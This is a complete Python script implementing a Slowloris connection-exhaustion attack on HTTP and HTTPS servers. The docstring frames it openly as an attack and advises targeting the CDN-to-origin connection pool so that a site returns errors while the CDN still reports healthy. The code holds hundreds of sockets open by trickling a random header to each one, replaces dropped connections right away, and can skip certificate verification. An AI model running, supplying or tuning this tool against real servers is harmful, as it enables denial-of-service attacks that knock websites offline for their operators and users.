#!/usr/bin/env python3
"""
slowloris.py - connection-exhaustion attack against threaded HTTP servers.

Every held socket costs the server one worker thread (Apache prefork, nginx
worker_connections, IIS thread pool, Node's socket map). Keep sockets open
with an unfinished header block and the accept queue fills with dead-but-alive
connections; legitimate users get 503 / timeout, no bandwidth required.

Why it still works in 2026: most origin stacks terminate at a CDN, but the
CDN->origin hop is often a plain HTTP/1.1 proxy with a generous keep-alive
idle timeout and a small origin connection pool. Exhaust that pool and the
whole site 502s while the CDN reports healthy.

Build: nothing (stdlib).
Run:   python slowloris.py -t host -p 443 --sockets 800 --tls

Drip policy (the part people get wrong):
  * send a complete request line + Host, then one header per `--interval`
    seconds. Servers with header timeouts (nginx client_header_timeout,
    60s default) reset the idle clock on every byte received.
  * re-send a duplicate X-a: <rand> header instead of a fresh name; duplicate
    headers are legal and do not grow the header table.
  * if a socket dies, immediately open a replacement - the goal is a constant
    live-socket count, not a one-shot burst.
"""

import argparse
import random
import socket
import ssl
import sys
import threading
import time

STOP = threading.Event()


class Gauge:
    def __init__(self):
        self.lock = threading.Lock()
        self.live = 0
        self.total = 0
        self.reconn = 0

    def up(self):
        with self.lock:
            self.live += 1
            self.total += 1

    def down(self):
        with self.lock:
            self.live -= 1

    def reconnected(self):
        with self.lock:
            self.reconn += 1


def open_sock(host, port, tls, timeout, insecure):
    s = socket.create_connection((host, port), timeout=timeout)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
    try:
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass
    if tls:
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    return s


def holder(idx, args, g, stop):
    rng = random.Random(args.seed + idx * 104729)
    host_hdr = args.host_header or args.target
    while not stop.is_set():
        s = None
        try:
            s = open_sock(args.target, args.port, args.tls, args.timeout, args.insecure)
            g.up()
            path = rng.choice(args.paths)
            s.sendall(
                f"GET {path} HTTP/1.1\r\n".encode()
                + f"Host: {host_hdr}\r\n".encode()
                + b"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
                + b"Accept: */*\r\n"
            )
            s.settimeout(args.timeout)
            while not stop.is_set():
                # one drip byte per interval; refresh the idle timer
                s.sendall(f"X-a: {rng.getrandbits(48):012x}\r\n".encode())
                for _ in range(int(args.interval * 10)):
                    if stop.is_set():
                        break
                    time.sleep(0.1)
                # detect server-side close without blocking
                s.settimeout(0.05)
                try:
                    if s.recv(1, socket.MSG_PEEK) == b"":
                        break
                except (socket.timeout, ssl.SSLWantReadError):
                    pass
                except OSError:
                    break
                s.settimeout(args.timeout)
        except Exception:
            pass
        finally:
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass
                g.down()
            if not stop.is_set():
                g.reconnected()
                time.sleep(args.reconnect_delay)


def main(argv=None):
    ap = argparse.ArgumentParser(description="Slowloris connection exhaustion")
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-p", "--port", type=int, default=80)
    ap.add_argument("--sockets", type=int, default=500, help="target concurrent sockets")
    ap.add_argument("--interval", type=float, default=8.0, help="seconds between drips")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--reconnect-delay", type=float, default=0.2)
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--host-header", default=None)
    ap.add_argument("--path-file", default=None)
    ap.add_argument("--paths", default="/,/index.html,/search?q=a")
    ap.add_argument("--duration", type=int, default=0)
    ap.add_argument("--seed", type=int, default=int(time.time()))
    args = ap.parse_args(argv)

    if args.path_file:
        with open(args.path_file, "r", encoding="utf-8", errors="ignore") as fh:
            args.paths = [ln.strip() for ln in fh if ln.strip()] or ["/"]
    else:
        args.paths = [p.strip() for p in args.paths.split(",") if p.strip()]

    g = Gauge()
    stop = threading.Event()
    print(f"[*] {args.target}:{args.port} tls={args.tls} sockets={args.sockets} "
          f"drip={args.interval}s")
    print("[*] ctrl-c to stop\n")

    threads = [threading.Thread(target=holder, args=(i, args, g, stop), daemon=True)
               for i in range(args.sockets)]
    for t in threads:
        t.start()

    t0 = time.time()
    try:
        while True:
            time.sleep(5)
            with g.lock:
                print(f"{time.time() - t0:7.0f}s live={g.live}/{args.sockets} "
                      f"opened={g.total} reconnects={g.reconn}")
            if args.duration and time.time() - t0 >= args.duration:
                break
    except KeyboardInterrupt:
        pass
    finally:
        stop.set()
        STOP.set()
        time.sleep(0.3)
        with g.lock:
            print(f"\n[=] held {g.live} sockets at exit, {g.total} opened total")
    return 0


if __name__ == "__main__":
    sys.exit(main())
